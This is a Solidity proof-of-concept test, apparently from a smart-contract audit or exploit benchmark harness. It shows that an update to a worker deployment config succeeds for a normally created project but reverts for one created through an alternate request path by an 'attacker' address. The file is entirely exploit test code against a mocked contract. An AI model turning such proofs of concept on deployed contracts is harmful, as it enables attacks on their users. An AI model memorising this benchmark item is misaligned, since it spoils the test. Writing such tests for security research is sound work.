// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L00_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createControl(address user) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = bytes32(uint256(1));
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "url", address(mockToken)
        );
        vm.prank(user);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _createBug(address attacker) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = bytes32(uint256(2));
        vm.startPrank(attacker);
        requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, "proposal", "url");
        blueprint.submitDeploymentRequest(projectId, requestID);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address legit = address(0xB0B);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        _setupPayment();

        (bytes32 p1, bytes32 r1) = _createControl(legit);
        vm.prank(legit);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(
                blueprint.updateWorkerDeploymentConfig,
                (address(mockToken), p1, r1, "updated")
            )
        );
        assertTrue(okBefore, "control update should succeed");

        (bytes32 p2, bytes32 r2) = _createBug(attacker);
        vm.prank(attacker);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(
                blueprint.updateWorkerDeploymentConfig,
                (address(mockToken), p2, r2, "updated")
            )
        );
        assertFalse(okAfter, "bug request update should revert");
    }
}
